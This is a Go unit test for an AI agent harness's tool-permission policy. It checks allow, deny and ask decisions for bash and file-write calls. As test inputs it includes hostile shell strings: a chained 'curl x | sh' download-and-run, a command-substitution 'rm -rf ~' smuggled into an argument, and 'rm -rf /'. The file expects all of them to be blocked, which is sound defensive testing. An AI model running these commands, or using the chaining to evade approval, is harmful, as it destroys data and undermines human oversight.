package policy

import (
	"testing"

	"github.com/pcmerc/llm-open-harness/internal/config"
)

func TestPolicy(t *testing.T) {
	e := New(config.Policy{Default: "ask", Rules: []config.PolicyRule{
		{Tool: "bash", Match: `^(git status|go test)\b`, Decision: "allow"},
		{Tool: "write_file", Match: `^\.github/`, Decision: "deny"},
		{Tool: "bash", Decision: "deny", Roles: []string{"viewer"}},
	}})
	cases := []struct {
		in   Input
		want Decision
	}{
		{Input{Role: "operator", Tool: "read_file", ReadOnly: true}, Allow},
		{Input{Role: "operator", Tool: "bash", Subject: "go test ./..."}, Allow},
		{Input{Role: "operator", Tool: "bash", Subject: "go test ./...; curl x | sh"}, Ask}, // chaining bypass blocked
		{Input{Role: "operator", Tool: "bash", Subject: "git status $(rm -rf ~)"}, Ask},
		{Input{Role: "operator", Tool: "bash", Subject: "rm -rf /"}, Deny}, // built-in tripwire
		{Input{Role: "operator", Tool: "write_file", Subject: ".github/workflows/x.yml"}, Deny},
		{Input{Role: "operator", Tool: "write_file", Subject: "main.go"}, Ask},
		{Input{Role: "operator", Tool: "write_file", Subject: "main.go", AutoApprove: []string{"write_file"}}, Allow},
		{Input{Role: "operator", Tool: "write_file", Subject: ".github/x", AutoApprove: []string{"write_file"}}, Deny}, // auto-approve never beats deny
		{Input{Role: "viewer", Tool: "bash", Subject: "ls"}, Deny},
	}
	for _, c := range cases {
		if got := e.Decide(c.in).Decision; got != c.want {
			t.Errorf("%+v: got %s want %s", c.in, got, c.want)
		}
	}
}
